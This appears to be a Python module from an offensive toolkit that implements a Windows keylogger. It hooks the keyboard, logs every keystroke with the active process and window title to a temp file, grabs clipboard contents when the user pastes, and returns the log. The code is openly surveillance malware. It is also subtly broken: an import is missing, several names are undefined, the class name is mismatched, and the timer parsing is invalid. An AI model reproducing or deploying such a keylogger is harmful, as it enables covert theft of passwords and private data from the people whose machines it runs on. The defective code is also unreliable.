from ctypes import byref, create_string_buffer,  c_ulong, windll
from io import StringIO

import os
import pythoncom
import pyWinhook as pyHook
import sys
import time
import win32clipboard

def create_temp_file(tempfilename):
    path = os.path.join(tempfile.gettempdir(),
        tempfilename
    )

    with open(path, "w", encoding="utf-8") as file:
        file.write(hta)
    return path

def write_file(path, content):
    with open(path, "a", encoding="utf-8") as file:
        file.write(f'{content}\n')

def read_all_file(path):
    with open(path, "r", encoding="utf-8") as file:
        return file.read()

class keylogger:
    def __init__(self, tempfilename):
        self.current_window = None
        self.tempfilename = tempfilename
        create_temp_file(tempfilename)

    def get_current_process(self):
        hwnd = windll.user32.GetForegroundWindow()
        pid = c_ulong(0)
        windll.user32.GetWindowThreadProcessId(hwnd, byref(pid))
        process_id = f'{pid.value}'

        executable = create_string_buffer(512)
        h_process = windll.kernel32.OpenProcess(0x400|0x10, False, pid)
        windll.psapi.GetModuleBaseNameA(h_process, None, byref(executable),512)

        window_title = create_string_buffer(512)
        windll.user32.GetWindowTextA(hwnd, byref(window_title), 512)
        try:
            self.current_window = window_title.value.decode()
        except UnicodeDecodeError as e:
            write_file(self.tempfilename,f'{e}: window name unknown')

        write_file(
            self.tempfilename,(
            '\n', process_id,
            executable.value.decode(), self.current_window
        ))

        windll.kernel32.CloseHandle(hwnd)
        windll.kernel32.CloseHandle(h_process)

    def mykeystroke(self, event):
        if event.WindowName != self.current_window:
            self.get_current_process()
        if 32 < event.Ascii < 127:
            write_file(self.tempfilename,(event.Ascii))
        else:
            if event.Key == 'V':
                win32clipboard.OpenClipboard()
                value = win32clipboard.GetClipboardData()
                win32clipboard.CloseClipboard()
                write_file(self.tempfilename,f'[PASTE] - {value}')
            else:
                write_file(self.tempfilename,f'{event.Key}')
        return True

def run():
    timer = int(args.get("timer", "5*60"))
    tempfilename = args.get("tempfilename","keylogger.txt")
    save_stdout = sys.stdout
    sys.stdout = StringIO()

    kl = KeyLogger()
    hm = pyHook.HookManager()
    hm.KeyDown = kl.mykeystroke
    hm.HookKeyboard()
    while time.thread_time() < timer:
        pythoncom.PumpWaitingMessages()

    log = sys.stdout.getvalue()
    sys.stdout = save_stdout
    return read_all_file(tempfilename)
